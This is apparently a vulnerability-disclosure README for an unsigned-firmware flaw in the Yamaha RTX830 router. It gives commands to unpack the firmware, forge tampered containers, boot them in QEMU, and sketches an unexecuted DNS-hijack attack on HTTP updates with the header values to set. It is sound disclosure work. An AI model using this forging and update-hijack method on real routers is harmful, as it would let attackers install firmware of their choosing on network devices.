# PoC — Yamaha RTX830 Rev.15.02.33: unsigned firmware container

All scripts use the Python standard library only (`python3 -I`). Nothing here needs a key or a secret:
that is the point.

| File | Purpose |
|---|---|
| `unpack.py <rtx830.bin> <outdir>` | read-only split of the container: 256-byte header + three gzip members (`part1.bin` exec image, `part2.bin` GUI texts, `part3.bin` boot loader) |
| `forge_tampered.py <rtx830.bin> <part1.bin> <out.bin>` | patches one string of the exec image (`Tue Jul 15 12:21:51 2025` at `part1.bin+0xbcac54` -> `Tampered-Image-B05-26`), re-deflates it with zlib, fixes only header word `0x0c` |
| `forge_blob0.py <rtx830.bin> <out.bin>` | zeroes the `CANZ3` magic and the 35-byte opaque header blob (`0x24..0x4b`), 39 bytes differ |
| `emu_boot.py <emu_dir> <sample> <outdir> <label>` | full-system QEMU boot of the vendor loader + a container (one VM at a time, exits by itself) |
| `disasm_ldr.py` | capstone listing of `part3.bin` with literal-pool annotation (used for `image/3.png`) |
| `evidence/` | logs of the runs shown in the report (`loader_disasm.txt`, `string_search.log`, `verify_offsets.log`, `unpack.log`, per-run `console.log` / `kernel_readable.txt` / `result.json` / `qemu.cmd`); `<work>` / `<report_dir>` replace the absolute scratch paths |

## 1. Unpack and forge

```sh
FW=/path/to/rtx830.bin          # sha256 42fe457d60e630741ce0a61e66fd08750799bb6079f15e3f5f00129cb076d5a8
mkdir -p work/rootfs
python3 -I unpack.py $FW work/rootfs
python3 -I forge_tampered.py $FW work/rootfs/part1.bin work/sample_tampered.bin   # -> evidence/forge_tampered.log
python3 -I forge_blob0.py   $FW work/sample_blob0.bin                             # -> evidence/forge_blob0.log
python3 -I disasm_ldr.py work/rootfs/part3.bin 0x0f410100 0 0x200 part3_head.dis
python3 -I disasm_ldr.py work/rootfs/part3.bin 0x0f410100 0x100 0x7200 part3.dis
```

## 2. Boot the vendor loader on the forged containers (QEMU 10.2.1, TCG)

The firmware is a bare-metal Enea OSE image (Cortex-A9, Marvell Armada 385). There is no QEMU model for the
board, so the runs use the lab set-up recorded by Codex in `../emulation_evidence/` (`README_run.md`):
`xilinx-zynq-a9` plus a small QEMU plugin that maps the Armada registers the firmware touches.
No vendor instruction is patched: `part3.bin` (the loader embedded in the firmware file) is placed at
`0x0f410100`, the container itself at `0x0f600000`, and the boot-mode byte at `0x2400c` selects the
external-memory path.

```sh
EMU=work/emu; mkdir -p $EMU/_work/rootfs
cp ../emulation_evidence/{mdio.c,tick.h,release.h,twsi.h,usb.h,mdio.h,rom.S} $EMU/
cp work/rootfs/part3.bin $EMU/_work/rootfs/
( cd $EMU && gcc -Wall -Wextra -Wno-unused-parameter -fPIC -O2 -shared -o _work/mdio.so mdio.c \
  && clang -target armv7-none-eabi -march=armv7-a -c rom.S -o _work/rom.o \
  && llvm-objcopy -O binary -j .text _work/rom.o _work/rom.bin )
cd $EMU
python3 emu_boot.py . $FW                    out/orig      original    # vendor file
python3 emu_boot.py . work/sample_tampered.bin out/tampered tampered    # -> evidence/tampered/
python3 emu_boot.py . work/sample_blob0.bin    out/blob0    blob0       # -> evidence/blob0/
pgrep -a qemu-system    # must show no B05-26 VM afterwards
```

Expected (see `evidence/*/console.log`, `evidence/*/kernel_readable.txt`):

| container | serial banner | RAMLOG |
|---|---|---|
| vendor file | `RTX830 Rev.15.02.33 (Tue Jul 15 12:21:51 2025)` | `Core startup complete.`, 144 tasks |
| `sample_tampered.bin` | `RTX830 Rev.15.02.33 (Tampered-Image-B05-26)` | `Core startup complete.`, 144 tasks |
| `sample_blob0.bin` | byte-identical to the vendor run | identical multiset |

## 3. Scenario that was NOT executed (no Ethernet in the lab)

Network attacker against HTTP revision-up, when the feature is enabled on the router
(`http revision-up permit`, a `http revision-up schedule`, or the DOWNLOAD button assigned with
`operation http revision-up permit`): answer DNS for `www.rtpro.yamaha.co.jp` or redirect the router's
plain-HTTP `GET /firmware/revision-up/rtx830.bin`, and serve a container built as in step 1 with a build of
the attacker's choice (update the revision fields at header `+0x18`/`+0x1a` = `15 / 2` and patch level `+0x20` = `33` (`0x21`), unless
`http revision-down permit` is on). The device-side strings that would appear are
`[DOWNLOAD] Now downloading %s revision`, `[DOWNLOAD] Writing to non-volatile memory`, `Restart by revision-up`.
No device, server or network was touched to produce this report.
